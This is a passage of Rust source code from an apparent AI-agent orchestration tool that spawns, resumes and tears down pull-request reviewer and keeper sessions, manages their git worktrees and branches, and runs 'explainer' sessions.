    pub(crate) fn keeper_worktree_exists(&self, pull_request_id: &str) -> bool {
        self.keeper_worktree_path(pull_request_id).exists()
    }

    /// The local branch a keeper session commits and pushes on
    /// (babysitting-a-request-by-hand): one per request, so the worktree beside
    /// it is never an orphan.
    fn keeper_branch(&self, pull_request_id: &str) -> String {
        format!("ariadne/keep-{pull_request_id}")
    }

    /// Bring the head of a merged request into the checkout, where only its
    /// merge is there. The merge alone does not say how many commits landed.
    pub(crate) async fn fetch_merged_head(
        &self,
        pull: &PullRequest,
        repo: &Repository,
    ) -> Result<()> {
        let repo_path = PathBuf::from(&repo.path);
        let remote = repo
            .forge
            .as_ref()
            .map_or("origin", |forge| forge.remote.as_str());
        self.git
            .fetch_pull_head(&repo_path, remote, pull.number)
            .await?;
        if !self.git.has_commit(&repo_path, &pull.head_sha).await? {
            anyhow::bail!("{remote} does not hold the head {}", pull.head_sha);
        }
        Ok(())
    }

    /// Bring the head of a request into the checkout. One the checkout lacks
    /// is fetched into `FETCH_HEAD` alone, from the head repository of a
    /// fork, else from the repository's own remote: the head branch may share
    /// its name with a branch of the checkout.
    pub(crate) async fn fetch_request_head(
        &self,
        pull: &PullRequest,
        repo: &Repository,
    ) -> Result<()> {
        let repo_path = PathBuf::from(&repo.path);
        // The head branch of a merged request is often gone.
        if pull.merge_sha.is_some()
            && !self.git.has_commit(&repo_path, &pull.head_sha).await?
            && let Err(e) = self.fetch_merged_head(pull, repo).await
        {
            tracing::warn!(pull_request = %pull.id, error = %e, "cannot fetch the head of the merged request");
        }
        if !self.git.has_commit(&repo_path, &pull.head_sha).await? {
            let from = pull.head_repo.clone().unwrap_or_else(|| {
                repo.forge
                    .as_ref()
                    .map_or_else(|| "origin".to_string(), |forge| forge.remote.clone())
            });
            self.git
                .fetch_head_of(&repo_path, &from, &pull.head_branch)
                .await
                .with_context(|| {
                    format!(
                        "fetching the head {} of pull request {}",
                        pull.head_sha, pull.id
                    )
                })?;
            if !self.git.has_commit(&repo_path, &pull.head_sha).await? {
                anyhow::bail!(
                    "{} of {from} does not hold the head {} of pull request {}",
                    pull.head_branch,
                    pull.head_sha,
                    pull.id
                );
            }
        }
        Ok(())
    }

    /// The worktree of a request the user reviews (reviewing-a-request),
    /// detached at the request's head: created on the first spawn, and moved to
    /// the head on every later call. The base branch is fetched into its
    /// remote-tracking ref alone.
    pub(crate) async fn review_worktree(
        &self,
        pull: &PullRequest,
        repo: &Repository,
    ) -> Result<PathBuf> {
        let worktree = self.pull_request_worktree_path(&pull.id);
        let repo_path = PathBuf::from(&repo.path);
        let remote = repo
            .forge
            .as_ref()
            .map_or_else(|| "origin".to_string(), |forge| forge.remote.clone());
        // The reviewer diffs against the forge's base: bring it current. A
        // failed fetch leaves the tracking ref it had, which `get_diff` reads.
        if let Err(e) = self
            .git
            .fetch_remote_base(&repo_path, &remote, &pull.base_branch)
            .await
        {
            tracing::warn!(pull_request = %pull.id, error = %e, "cannot fetch the base branch");
        }
        self.fetch_request_head(pull, repo).await?;
        if worktree.is_dir() {
            self.git
                .checkout_detached(&worktree, &pull.head_sha)
                .await?;
            return Ok(worktree);
        }
        std::fs::create_dir_all(&self.cfg.worktree_root)?;
        self.git.prune_worktrees(&repo_path).await.ok();
        self.git
            .add_detached_worktree(&repo_path, &worktree, &pull.head_sha)
            .await?;
        Ok(worktree)
    }

    /// The worktree of a request the user keeps by hand
    /// (babysitting-a-request-by-hand), on a local branch cut from the fetched
    /// head branch: created on the first spawn alone. Unlike
    /// [`Self::review_worktree`] this worktree commits and pushes, so a later
    /// call never moves it back to the head — that would throw away work the
    /// keeper has not pushed yet.
    pub(crate) async fn keeper_worktree(
        &self,
        pull: &PullRequest,
        repo: &Repository,
    ) -> Result<(PathBuf, String)> {
        let worktree = self.keeper_worktree_path(&pull.id);
        let branch = self.keeper_branch(&pull.id);
        if worktree.is_dir() {
            return Ok((worktree, branch));
        }
        let repo_path = PathBuf::from(&repo.path);
        let at = match self.git.has_commit(&repo_path, &pull.head_sha).await? {
            true => pull.head_sha.clone(),
            false => {
                let from = self.keeper_remote(pull, repo).await?;
                self.git
                    .fetch_head_of(&repo_path, &from, &pull.head_branch)
                    .await
                    .with_context(|| {
                        format!(
                            "fetching the head branch {} of pull request {}",
                            pull.head_branch, pull.id
                        )
                    })?;
                "FETCH_HEAD".to_string()
            }
        };
        std::fs::create_dir_all(&self.cfg.worktree_root)?;
        self.git.prune_worktrees(&repo_path).await.ok();
        self.git
            .add_worktree_at(&repo_path, &worktree, &branch, &at)
            .await?;
        Ok((worktree, branch))
    }

    /// Where a keeper pushes a fix to, and checks its safety against
    /// (babysitting-a-request-by-hand): the repository's own configured remote,
    /// whatever protocol it uses, for a head on the same repository — the forge
    /// always reports that one over HTTPS, which an SSH-only remote cannot push
    /// to — or, for a genuine fork, that remote's own push URL, with the fork's
    /// owner and name swapped in for the one it is configured with. A fork
    /// needs authenticated transport to fetch a private one, same as to push to
    /// it, and the push URL is the one the user's credentials are actually set
    /// up for — the fetch URL is often plain HTTPS even where the push one is
    /// SSH, exactly because fetching never used to need to authenticate. Falls
    /// back to the forge's own URL where the configured remote's own cannot be
    /// read or rewritten.
    async fn keeper_remote(&self, pull: &PullRequest, repo: &Repository) -> Result<String> {
        let configured = repo
            .forge
            .as_ref()
            .map_or_else(|| "origin".to_string(), |forge| forge.remote.clone());
        let Some(head_repo) = pull.head_repo.as_deref() else {
            return Ok(configured);
        };
        let Some(forge) = repo.forge.as_ref() else {
            return Ok(head_repo.to_string());
        };
        let Some(parsed) = crate::forge::Remote::parse(head_repo) else {
            return Ok(head_repo.to_string());
        };
        if parsed.host.eq_ignore_ascii_case(&forge.host)
            && parsed.owner.eq_ignore_ascii_case(&forge.owner)
            && parsed.name.eq_ignore_ascii_case(&forge.name)
        {
            return Ok(configured);
        }
        let repo_path = Path::new(&repo.path);
        Ok(
            match self.git.remote_push_url(repo_path, &configured).await.ok() {
                Some(url) => crate::forge::Remote::rewrite(&url, &parsed)
                    .unwrap_or_else(|| head_repo.to_string()),
                None => head_repo.to_string(),
            },
        )
    }

    /// The command a keeper session pushes a fix with
    /// (babysitting-a-request-by-hand): its local branch onto the request's own
    /// head branch, on the request's head repository.
    ///
    /// The agent runs this line in its own shell, so the remote and the
    /// head branch are each quoted into one argument: a head branch may
    /// hold `$`, `(`, `;`, `|`, `&` or a backtick, none of which git's own
    /// ref rules forbid.
    async fn keeper_push_command(&self, pull: &PullRequest, repo: &Repository) -> Result<String> {
        Ok(format!(
            "git push {} HEAD:{}",
            shell_quote(&self.keeper_remote(pull, repo).await?),
            shell_quote(&pull.head_branch)
        ))
    }

    /// Whether a keeper's local branch is safe for teardown to discard
    /// (babysitting-a-request-by-hand): its tip is already what the request's
    /// head repository has for the head branch, read with `git ls-remote`
    /// rather than a fetch. Where the remote carries no such branch any more —
    /// a merge that deleted it, most often — safe instead where the request is
    /// actually merged and the local tip is exactly the head the forge itself
    /// last read for it: an unmerged request whose source vanished has nowhere
    /// else its commit is known, whatever head the forge last read, so teardown
    /// must not throw away the only copy of it either way.
    async fn keeper_branch_is_safe_to_discard(
        &self,
        repo_path: &Path,
        pull: &PullRequest,
        repo: &Repository,
        branch: &str,
    ) -> Result<bool> {
        let local = self.git.branch_tip(repo_path, branch).await?;
        let remote = self.keeper_remote(pull, repo).await?;
        Ok(
            match self
                .git
                .remote_branch_tip(repo_path, &remote, &pull.head_branch)
                .await?
            {
                Some(tip) => tip == local,
                None => pull.state == "merged" && local == pull.head_sha,
            },
        )
    }

    /// Refuse a second live session of `seat` on one request.
    async fn assert_no_live_pull_request_session(
        &self,
        pull_request_id: &str,
        seat: Seat,
    ) -> Result<()> {
        for session in self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull_request_id.to_string()),
                live_only: true,
                ..Default::default()
            })
            .await?
        {
            if session.seat() == Some(seat) && self.session_process_alive(&session).await {
                return Err(anyhow!(
                    "a live {} session already watches pull request {pull_request_id}: {}",
                    seat.as_str(),
                    session.id
                ));
            }
        }
        Ok(())
    }

    /// Refuse a reviewer or a keeper session on a head branch git itself
    /// would refuse as a ref name.
    ///
    /// Nothing between here and a real `git` call ever runs a shell over
    /// the branch — `GitManager` always passes it as its own argument, and
    /// the keeper's push command is quoted into one
    /// (babysitting-a-request-by-hand) — but a forge that hands back a value
    /// git's own ref rules reject is sending something no real branch ever is,
    /// so no worktree, fetch or session starts on it. The refusal is recorded
    /// on the request the same way a spawn-retry budget running out already is,
    /// since both are automatic recovery giving up on this row (pull-requests).
    async fn assert_valid_head_branch(&self, pull: &PullRequest, seat: Seat) -> Result<()> {
        if ariadne_core::probe::probe_status(
            "git",
            &["check-ref-format", "--branch", &pull.head_branch],
        )
        .await
        {
            return Ok(());
        }
        let _ = match seat {
            Seat::Reviewer => {
                self.store
                    .set_pull_request_reviewer_given_up(&pull.id, false)
                    .await
            }
            Seat::Keeper => {
                self.store
                    .set_pull_request_keeper_given_up(&pull.id, false)
                    .await
            }
            _ => Ok(()),
        };
        Err(anyhow!(
            "pull request {} names a head branch git refuses as a ref: {:?}",
            pull.id,
            pull.head_branch
        ))
    }

    /// Start a fresh review session on a request: its worktree detached at
    /// the head, a row on the operation's task and agent, with no goal, titled by the
    /// request, and an agent on `pin` that loads `pr-reviewer` and is briefed
    /// on the request.
    pub async fn spawn_pull_request_session(
        &self,
        pull: &PullRequest,
        pin: AgentPin,
        owner: Option<&PrOperationOwner>,
    ) -> Result<AgentSession> {
        let seat = Seat::Reviewer;
        self.assert_valid_head_branch(pull, seat).await?;
        self.assert_no_live_pull_request_session(&pull.id, seat)
            .await?;
        let repo = self.store.get_repository(&pull.repository_id).await?;
        let worktree = self.review_worktree(pull, &repo).await?;
        let session = self
            .store
            .create_session(NewSession {
                goal_id: None,
                task_id: owner.map(|o| o.task.id.clone()),
                seat: Some(seat),
                task_agent_id: owner.map(|o| o.agent.id.clone()),
                model: pin.model,
                effort: pin.effort,
                worktree_path: Some(worktree.display().to_string()),
                pull_request_id: Some(pull.id.clone()),
            })
            .await?;
        let briefing = self.pull_request_briefing_of(pull, &repo, &worktree);
        let skills = match owner {
            Some(owner) => self.store.agent_skills(&owner.agent.id).await?,
            None => self.review_skills(pull).await?,
        };
        let ctx = self
            .spawn_ctx_with(&session, worktree, briefing, skills)
            .await?;
        let plan = plan_spawn(&ctx)?;
        self.launch(&session, plan, &ctx.launch_id).await?;
        // The rows this one replaces on the request's seat say nothing more.
        for previous in self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull.id.clone()),
                ..Default::default()
            })
            .await?
        {
            if previous.id != session.id
                && previous.seat() == Some(seat)
                && previous.attention_reason().is_some()
            {
                let _ = self.store.clear_session_attention(&previous.id).await;
            }
        }
        self.store
            .get_session(&session.id)
            .await
            .map_err(Into::into)
    }

    /// Put a request's session back on its feet, as a column's agent is
    /// (scheduler-attention-and-watchdogs): the same row, on the conversation
    /// it left behind, in its worktree. A fresh session is spawned where there
    /// is nothing to resume, where the last launch died on arrival, or where
    /// the pin moved since the last session started: an agent's conversation
    /// keeps its model.
    ///
    /// The resume carries the request's briefing again: one short turn that
    /// ends, after which the session waits on the forge for its next news.
    /// A resume with no instruction would leave the agent `running` on no
    /// turn at all, which the watchdog reads as a turn that never ends.
    pub(crate) async fn resume_pull_request_session(
        &self,
        pull: &PullRequest,
        pin: AgentPin,
        owner: Option<&PrOperationOwner>,
    ) -> Result<AgentSession> {
        let seat = Seat::Reviewer;
        self.assert_valid_head_branch(pull, seat).await?;
        let previous = self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull.id.clone()),
                ..Default::default()
            })
            .await?
            .into_iter()
            .rev()
            .find(|s| s.seat() == Some(seat));
        // A conversation runs on the model it started on, so a pin the
        // user changed since is a fresh session on the new one.
        let Some((previous, internal)) = previous
            .filter(|s| !s.died_on_arrival())
            .filter(|s| s.model == pin.model && s.effort == pin.effort)
            // A session belongs to the operation that started it: a new
            // task, or a session from before operation tasks, starts a new one.
            .filter(|s| s.task_id.as_deref() == owner.map(|o| o.task.id.as_str()))
            .and_then(|s| s.internal_session_id.clone().map(|internal| (s, internal)))
        else {
            return self.spawn_pull_request_session(pull, pin, owner).await;
        };
        self.assert_no_live_pull_request_session(&pull.id, seat)
            .await?;
        let repo = self.store.get_repository(&pull.repository_id).await?;
        let worktree = self.review_worktree(pull, &repo).await?;
        let session = self
            .store
            .restart_session(&previous.id, Some(&worktree.display().to_string()))
            .await?;
        let briefing = self.pull_request_briefing_of(pull, &repo, &worktree);
        self.launch_resumed(&session, worktree, &internal, &briefing)
            .await
    }

    /// The briefing a request's review session is started and resumed on.
    pub(crate) fn pull_request_briefing_of(
        &self,
        pull: &PullRequest,
        repo: &Repository,
        worktree: &Path,
    ) -> String {
        let login = repo
            .forge
            .as_ref()
            .and_then(|forge| forge.login.clone())
            .unwrap_or_default();
        prompts::pull_request_briefing(
            ariadne_store::defaults::pull_request_briefing_prompt(),
            pull,
            &worktree.display().to_string(),
            &login,
        )
    }

    /// Start a fresh keeper session on a request asked
    /// for by hand (babysitting-a-request-by-hand): its worktree on a local
    /// branch cut from the fetched head, a row on the operation's task and
    /// agent, with no goal, titled by the request, and an agent on `pin` that
    /// loads `pr-babysit` and is briefed on the request.
    pub async fn spawn_keeper_session(
        &self,
        pull: &PullRequest,
        pin: AgentPin,
        owner: Option<&PrOperationOwner>,
    ) -> Result<AgentSession> {
        let seat = Seat::Keeper;
        self.assert_valid_head_branch(pull, seat).await?;
        self.assert_no_live_pull_request_session(&pull.id, seat)
            .await?;
        let repo = self.store.get_repository(&pull.repository_id).await?;
        let (worktree, branch) = self.keeper_worktree(pull, &repo).await?;
        let session = self
            .store
            .create_session(NewSession {
                goal_id: None,
                task_id: owner.map(|o| o.task.id.clone()),
                seat: Some(seat),
                task_agent_id: owner.map(|o| o.agent.id.clone()),
                model: pin.model,
                effort: pin.effort,
                worktree_path: Some(worktree.display().to_string()),
                pull_request_id: Some(pull.id.clone()),
            })
            .await?;
        let briefing = self
            .keeper_briefing_of(pull, &repo, &worktree, &branch)
            .await?;
        let skills = match owner {
            Some(owner) => self.store.agent_skills(&owner.agent.id).await?,
            None => self.keeper_skills(pull).await?,
        };
        let ctx = self
            .spawn_ctx_with(&session, worktree, briefing, skills)
            .await?;
        let plan = plan_spawn(&ctx)?;
        self.launch(&session, plan, &ctx.launch_id).await?;
        for previous in self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull.id.clone()),
                ..Default::default()
            })
            .await?
        {
            if previous.id != session.id
                && previous.seat() == Some(seat)
                && previous.attention_reason().is_some()
            {
                let _ = self.store.clear_session_attention(&previous.id).await;
            }
        }
        self.store
            .get_session(&session.id)
            .await
            .map_err(Into::into)
    }

    /// Put a request's keeper session back on its feet
    /// (babysitting-a-request-by-hand), as
    /// [`Self::resume_pull_request_session`] does a reviewer's.
    pub(crate) async fn resume_keeper_session(
        &self,
        pull: &PullRequest,
        pin: AgentPin,
        owner: Option<&PrOperationOwner>,
    ) -> Result<AgentSession> {
        let seat = Seat::Keeper;
        self.assert_valid_head_branch(pull, seat).await?;
        let previous = self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull.id.clone()),
                ..Default::default()
            })
            .await?
            .into_iter()
            .rev()
            .find(|s| s.seat() == Some(seat));
        let Some((previous, internal)) = previous
            .filter(|s| !s.died_on_arrival())
            .filter(|s| s.model == pin.model && s.effort == pin.effort)
            // A session belongs to the operation that started it: a new
            // task, or a session from before operation tasks, starts a new one.
            .filter(|s| s.task_id.as_deref() == owner.map(|o| o.task.id.as_str()))
            .and_then(|s| s.internal_session_id.clone().map(|internal| (s, internal)))
        else {
            return self.spawn_keeper_session(pull, pin, owner).await;
        };
        self.assert_no_live_pull_request_session(&pull.id, seat)
            .await?;
        let repo = self.store.get_repository(&pull.repository_id).await?;
        let (worktree, branch) = self.keeper_worktree(pull, &repo).await?;
        let session = self
            .store
            .restart_session(&previous.id, Some(&worktree.display().to_string()))
            .await?;
        let briefing = self
            .keeper_briefing_of(pull, &repo, &worktree, &branch)
            .await?;
        self.launch_resumed(&session, worktree, &internal, &briefing)
            .await
    }

    /// The briefing a request's keeper session is started and resumed on
    /// (babysitting-a-request-by-hand): the request, its worktree and local
    /// branch, and the command that pushes a fix to it.
    pub(crate) async fn keeper_briefing_of(
        &self,
        pull: &PullRequest,
        repo: &Repository,
        worktree: &Path,
        branch: &str,
    ) -> Result<String> {
        let login = repo
            .forge
            .as_ref()
            .and_then(|forge| forge.login.clone())
            .unwrap_or_default();
        Ok(prompts::pull_request_keeper_briefing(
            ariadne_store::defaults::pull_request_keeper_briefing_prompt(),
            pull,
            &worktree.display().to_string(),
            branch,
            &login,
            &self.keeper_push_command(pull, repo).await?,
        ))
    }

    /// Kill every session of a request, reviewer's and keeper's alike, and
    /// remove both their worktrees and the keeper's local branch: what
    /// Ariadne takes down when it stops working on a request whole.
    ///
    /// `pull` is the request's live read, where the caller has one: the
    /// keeper's own safety check reads its head branch and repository off
    /// it. Without one — the forge integration off, so nothing has read
    /// it — the keeper's worktree and branch are left on disk rather than
    /// guessed safe.
    pub(crate) async fn end_pull_request_sessions(
        &self,
        pull_request_id: &str,
        repository_id: &str,
        pull: Option<&PullRequest>,
    ) -> Result<()> {
        self.end_seated_pull_request_work(pull_request_id, repository_id, Seat::Reviewer, None)
            .await?;
        self.end_seated_pull_request_work(pull_request_id, repository_id, Seat::Keeper, pull)
            .await
    }

    /// Kill a request's reviewer session and remove its worktree alone
    /// (reviewing-a-request): a keeper session the same row still carries, if
    /// any, is left running.
    pub(crate) async fn end_reviewer_sessions(
        &self,
        pull_request_id: &str,
        repository_id: &str,
    ) -> Result<()> {
        self.end_seated_pull_request_work(pull_request_id, repository_id, Seat::Reviewer, None)
            .await
    }

    /// Kill a request's keeper session, remove its worktree and delete its
    /// local branch (babysitting-a-request-by-hand): a reviewer session the
    /// same row still carries, if any, is left running. `pull` is the request's
    /// live read, which the keeper's own safety check reads its head branch and
    /// repository off.
    pub(crate) async fn end_keeper_sessions(
        &self,
        pull_request_id: &str,
        repository_id: &str,
        pull: &PullRequest,
    ) -> Result<()> {
        self.end_seated_pull_request_work(pull_request_id, repository_id, Seat::Keeper, Some(pull))
            .await
    }

    /// Kill every live session of `seat` on a request and remove its
    /// worktree; a keeper's local branch goes with it, since nothing but
    /// the keeper ever commits there.
    ///
    /// A keeper's worktree and branch are removed only once its work is
    /// confirmed safe to discard (babysitting-a-request-by-hand): a failed
    /// removal is returned rather than swallowed, so the scheduler retries
    /// teardown instead of deleting the row over a worktree still on disk.
    async fn end_seated_pull_request_work(
        &self,
        pull_request_id: &str,
        repository_id: &str,
        seat: Seat,
        pull: Option<&PullRequest>,
    ) -> Result<()> {
        let repo = self.store.get_repository(repository_id).await?;
        let repo_path = PathBuf::from(&repo.path);
        let sessions: Vec<AgentSession> = self
            .store
            .list_sessions(SessionFilter {
                pull_request_id: Some(pull_request_id.to_string()),
                ..Default::default()
            })
            .await?
            .into_iter()
            .filter(|s| s.seat() == Some(seat))
            .collect();
        for session in &sessions {
            if session.status().is_live() || self.acp.is_running(&session.id) {
                tracing::info!(pull_request = %pull_request_id, session = %session.id, "the request ended, killing its session");
                self.kill_session(&session.id).await.ok();
            }
        }
        let mut worktrees: Vec<PathBuf> = sessions
            .iter()
            .filter_map(|s| s.worktree_path.as_deref().map(PathBuf::from))
            .collect();
        worktrees.push(match seat {
            Seat::Keeper => self.keeper_worktree_path(pull_request_id),
            _ => self.pull_request_worktree_path(pull_request_id),
        });
        worktrees.sort();
        worktrees.dedup();
        let keeper_branch = match seat {
            Seat::Keeper => Some(self.keeper_branch(pull_request_id)),
            _ => None,
        };
        // Computed once, whether or not a worktree still exists: a branch
        // nobody checked out any more can still hold a commit the
        // request's head repository never got, and teardown must not
        // drop the only reference to it (babysitting-a-request-by-hand).
        let branch_safe = match &keeper_branch {
            Some(branch) if self.git.branch_exists(&repo_path, branch).await? => match pull {
                Some(pull) => {
                    self.keeper_branch_is_safe_to_discard(&repo_path, pull, &repo, branch)
                        .await?
                }
                None => false,
            },
            _ => true,
        };
        let mut preserved = false;
        for worktree in worktrees.iter().filter(|w| w.exists()) {
            if keeper_branch.is_some() {
                let clean = self.git.is_clean(worktree).await?;
                if !clean || !branch_safe {
                    tracing::warn!(pull_request = %pull_request_id, worktree = %worktree.display(), "the keeper's worktree holds work the request's head lacks, leaving it on disk");
                    preserved = true;
                    continue;
                }
            }
            tracing::info!(pull_request = %pull_request_id, worktree = %worktree.display(), "removing the request's worktree");
            self.end_explainers_in(worktree).await?;
            self.git.remove_worktree(&repo_path, worktree).await?;
        }
        self.git.prune_worktrees(&repo_path).await.ok();
        if let Some(branch) = &keeper_branch
            && !preserved
            && branch_safe
            && self.git.branch_exists(&repo_path, branch).await?
        {
            self.git.delete_branch(&repo_path, branch).await?;
        }
        Ok(())
    }

    /// A pull request session's switch: its worktree, its briefing, and no
    /// resume text — the next news is what it works on. A keeper session
    /// keeps its own worktree and branch; a reviewer's moves to the head.
    async fn pull_request_switch(&self, old: &AgentSession) -> Result<SwitchPlan> {
        let pull = self
            .pull_view(old.pull_request_id.as_deref().unwrap_or_default())
            .await?;
        let repo = self.store.get_repository(&pull.repository_id).await?;
        let (worktree, briefing) = match old.seat() {
            Some(Seat::Keeper) => {
                let (worktree, branch) = self.keeper_worktree(&pull, &repo).await?;
                let briefing = self
                    .keeper_briefing_of(&pull, &repo, &worktree, &branch)
                    .await?;
                (worktree, briefing)
            }
            _ => {
                let worktree = self.review_worktree(&pull, &repo).await?;
                let briefing = self.pull_request_briefing_of(&pull, &repo, &worktree);
                (worktree, briefing)
            }
        };
        Ok(SwitchPlan {
            worktree: Some(worktree.display().to_string()),
            cwd: worktree,
            briefing: Some(briefing),
            resume: None,
        })
    }
}

/// The explainer of a change (explanations): one session per explanation, with
/// no conversation before it and none after it.
impl Launcher {
    /// Start an explanation: its row, its session and an agent on the
    /// session, briefed with `briefing` in the worktree `new` names. A start
    /// that got no agent up leaves the explanation `failed`.
    pub(crate) async fn spawn_explainer(
        &self,
        new: NewExplanation,
        briefing: String,
    ) -> Result<StartedExplainer> {
        let worktree = PathBuf::from(&new.worktree_path);
        let (explanation, session) = self.store.start_explanation(new).await?;
        let setup = self.acp.follow_setup(&session.id);
        if let Err(e) = self.spawn(&session, worktree, briefing).await {
            self.acp.report_setup(&session.id, Setup::Ended);
            let why = format!("the explainer did not start: {e:#}");
            self.store.fail_explanation(&explanation.id, &why).await?;
            self.store
                .set_session_status(&session.id, SessionStatus::Failed)
                .await?;
            return Err(e);
        }
        Ok(StartedExplainer {
            explanation,
            session,
            setup,
        })
    }

    /// Wait until the agent of a started explainer took the picked model and
    /// effort. An agent that does not take them ends here, whether it refuses
    /// the pick, ends, asks for a login or needs too long: its explanation
    /// fails, and the reason is the error.
    pub(crate) async fn explainer_ready(&self, started: StartedExplainer) -> Result<Explanation> {
        let StartedExplainer {
            explanation,
            session,
            setup,
        } = started;
        let limit = self.acp.timeouts().explainer_setup;
        let why = match tokio::time::timeout(limit, setup).await {
            Ok(Ok(Setup::Ready)) => {
                return Ok(self.store.get_explanation(&explanation.id).await?);
            }
            Ok(Ok(Setup::PinRefused(why))) => {
                self.end_explainer(&session, &why).await?;
                return Err(PinRefused(why).into());
            }
            Ok(Ok(Setup::LoginRequired(why))) => {
                format!("its agent needs you to sign in, then to start again: {why}")
            }
            Ok(Ok(Setup::Ended) | Err(_)) => {
                attention::last_session_error(&self.store, &session.id)
                    .await?
                    .unwrap_or_else(|| "it ended before it was ready".into())
            }
            Err(_) => format!("its agent did not take the model and the effort in {limit:?}"),
        };
        let why = format!("the explainer did not start: {why}");
        self.end_explainer(&session, &why).await?;
        Err(anyhow!(why))
    }

    /// Cut a detached worktree at `head` for an explanation of a change that
    /// has no worktree of its own on disk. A cut that fails leaves nothing behind.
    pub(crate) async fn cut_explanation_worktree(
        &self,
        repo: &Path,
        head: &str,
    ) -> Result<PathBuf> {
        let worktree = self.cfg.worktree_root.join(format!(
            "{EXPLANATION_CUT_PREFIX}{}",
            ariadne_core::id::new_id()
        ));
        std::fs::create_dir_all(&self.cfg.worktree_root)?;
        if let Err(e) = self.git.add_detached_worktree(repo, &worktree, head).await {
            // A failed hook leaves the worktree that Git added before it ran.
            if worktree.exists() {
                remove_cut(&self.git, &worktree).await;
            }
            self.git.prune_worktrees(repo).await.ok();
            return Err(e);
        }
        Ok(worktree)
    }

    /// The worktree cut for the explanation of `session`, where it has one.
    pub(crate) fn explanation_cut(&self, session: &AgentSession) -> Option<PathBuf> {
        let worktree = PathBuf::from(session.worktree_path.as_deref()?);
        self.is_explanation_cut(&worktree).then_some(worktree)
    }

    fn is_explanation_cut(&self, worktree: &Path) -> bool {
        worktree.parent() == Some(self.cfg.worktree_root.as_path())
            && worktree
                .file_name()
                .and_then(|name| name.to_str())
                .is_some_and(|name| name.starts_with(EXPLANATION_CUT_PREFIX))
    }

    /// Remove the worktree of `cut`, whose explainer has no agent left.
    pub(crate) async fn remove_explanation_cut(&self, cut: &Path) {
        remove_cut(&self.git, cut).await;
    }

    /// Remove each cut worktree with no running explanation: what a daemon
    /// that stopped left behind. Run once, before the daemon serves a start.
    pub async fn remove_stale_explanation_cuts(&self) -> Result<()> {
        let entries = match std::fs::read_dir(&self.cfg.worktree_root) {
            Ok(entries) => entries,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(()),
            Err(e) => return Err(e.into()),
        };
        let mut running = Vec::new();
        for session in self.store.unsettled_explainers().await? {
            if let Some(explanation) = self.store.explanation_of_session(&session.id).await?
                && explanation.is_running()
            {
                running.extend(self.explanation_cut(&session));
            }
        }
        for entry in entries {
            let worktree = entry?.path();
            if self.is_explanation_cut(&worktree) && !running.contains(&worktree) {
                remove_cut(&self.git, &worktree).await;
            }
        }
        Ok(())
    }

    /// End every explainer that reads in `worktree`, which is about to go.
    async fn end_explainers_in(&self, worktree: &Path) -> Result<()> {
        for session in self.store.unsettled_explainers().await? {
            if session.worktree_path.as_deref().map(Path::new) == Some(worktree) {
                self.end_explainer(&session, "the worktree of the change was removed")
                    .await?;
            }
        }
        Ok(())
    }

    /// End an explainer now: its explanation fails for `reason` where it
    /// still runs, and its agent is reaped before this returns.
    pub(crate) async fn end_explainer(&self, session: &AgentSession, reason: &str) -> Result<()> {
        if let Some(explanation) = self.store.explanation_of_session(&session.id).await? {
            self.store.fail_explanation(&explanation.id, reason).await?;
        }
        kill_gated_session(&self.store, &self.acp, &session.id)
            .await?
            .await;
        if let Some(cut) = self.explanation_cut(session) {
            self.remove_explanation_cut(&cut).await;
        }
        Ok(())
    }
}

/// The start of the name of each worktree cut for an explanation
/// (explanations).
const EXPLANATION_CUT_PREFIX: &str = "explain-";

/// Remove a worktree cut for an explanation. Git runs inside it, which needs
/// no repository row. Where Git cannot, as with its repository gone from
/// disk, the directory goes alone. A failure waits for the next start.
/// An explainer whose agent is on its way up ([`Launcher::explainer_ready`]).
pub(crate) struct StartedExplainer {
    explanation: Explanation,
    session: AgentSession,
    setup: tokio::sync::oneshot::Receiver<Setup>,
}

/// The agent does not run the model or the effort of a start, for this reason.
#[derive(Debug)]
pub(crate) struct PinRefused(String);

impl std::fmt::Display for PinRefused {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for PinRefused {}

async fn remove_cut(git: &GitManager, worktree: &Path) {
    if !worktree.exists() {
        return;
    }
    if let Err(e) = git.remove_worktree(worktree, worktree).await {
        tracing::warn!(worktree = %worktree.display(), error = %e, "git cannot remove the explanation's worktree, removing its directory");
        if let Err(e) = std::fs::remove_dir_all(worktree) {
            tracing::warn!(worktree = %worktree.display(), error = %e, "removing the explanation's worktree failed");
        }
    }
}

/// The most of a switched session's history its successor is handed, in
/// characters.
const HANDOFF_BUDGET: usize = 240_000;

/// What a switch starts its new session with, by seat: where it runs, and
/// the briefing and resume text around the handoff.
/// The report of the column before `step`, as the last forward move into
/// `step` carried it, before the entry `transitions` ends on. The entry is
/// left out: where the task came forward, its reason is the return part's
/// `Reason:`, and it is said there only: what a fresh session that goes back
/// to a column it saw before has as `Previous:`. Empty when no column came
/// before it.
pub(crate) fn previous_report<'a>(
    transitions: &'a [ariadne_store::TaskTransition],
    steps: &[ariadne_store::GoalStep],
    step: &ariadne_store::GoalStep,
) -> &'a str {
    transitions[..transitions.len().saturating_sub(1)]
        .iter()
        .rev()
        .find(|t| {
            t.to_status == "in_progress"
                && t.to_step.as_ref() == Some(&step.id)
                && t.from_step.as_ref().is_some_and(|id| {
                    steps
                        .iter()
                        .any(|s| &s.id == id && s.ordinal < step.ordinal)
                })
        })
        .and_then(|t| t.reason.as_deref())
        .unwrap_or("")
}

/// What one agent works: the step that the task is on or enters, and the part
/// of it that the agent has. The part is a member of a parallel step, and the
/// step itself elsewhere: the moves of the task name the step, and the texts
/// for the agent name its part.
#[derive(Clone, Copy)]
pub(crate) struct StepWork<'a> {
    pub(crate) step: &'a ariadne_store::GoalStep,
    pub(crate) part: &'a ariadne_store::GoalStep,
}

impl<'a> StepWork<'a> {
    /// What the agent staffed on `column` has of `step`. None where it works
    /// no part of it.
    pub(crate) fn of(
        steps: &[ariadne_store::GoalStep],
        step: &'a ariadne_store::GoalStep,
        column: &str,
    ) -> Option<Self> {
        let part = match step.is_parallel() {
            true => step.members.iter().find(|member| member.id == column)?,
            false if ariadne_store::agent_column(steps, &step.id) == column => step,
            false => return None,
        };
        Some(Self { step, part })
    }
}

struct SwitchPlan {
    /// The worktree the new row records.
    worktree: Option<String>,
    cwd: PathBuf,
    briefing: Option<String>,
